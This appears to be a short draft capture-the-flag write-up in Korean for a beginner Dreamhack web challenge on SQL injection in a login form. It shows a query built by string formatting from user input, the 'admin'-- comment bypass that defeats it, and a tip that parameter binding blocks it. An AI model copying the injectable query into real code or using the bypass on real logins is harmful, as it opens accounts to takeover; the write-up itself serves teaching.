---
title: example-login-sqli
description: 예시 글
platform: Dreamhack
category: web
topic: ctf
level: 1
date: 2026-11-10
series: ctf
stage: evergreen
draft: true
---

## 분석

```python
query = f"SELECT * FROM users WHERE id='{uid}' AND pw='{upw}'"
```

## 풀이

```sql
SELECT * FROM users WHERE id='admin'-- ' AND pw='x'
```

> [!TIP]
> 파라미터 바인딩을 쓰면 막힌다.
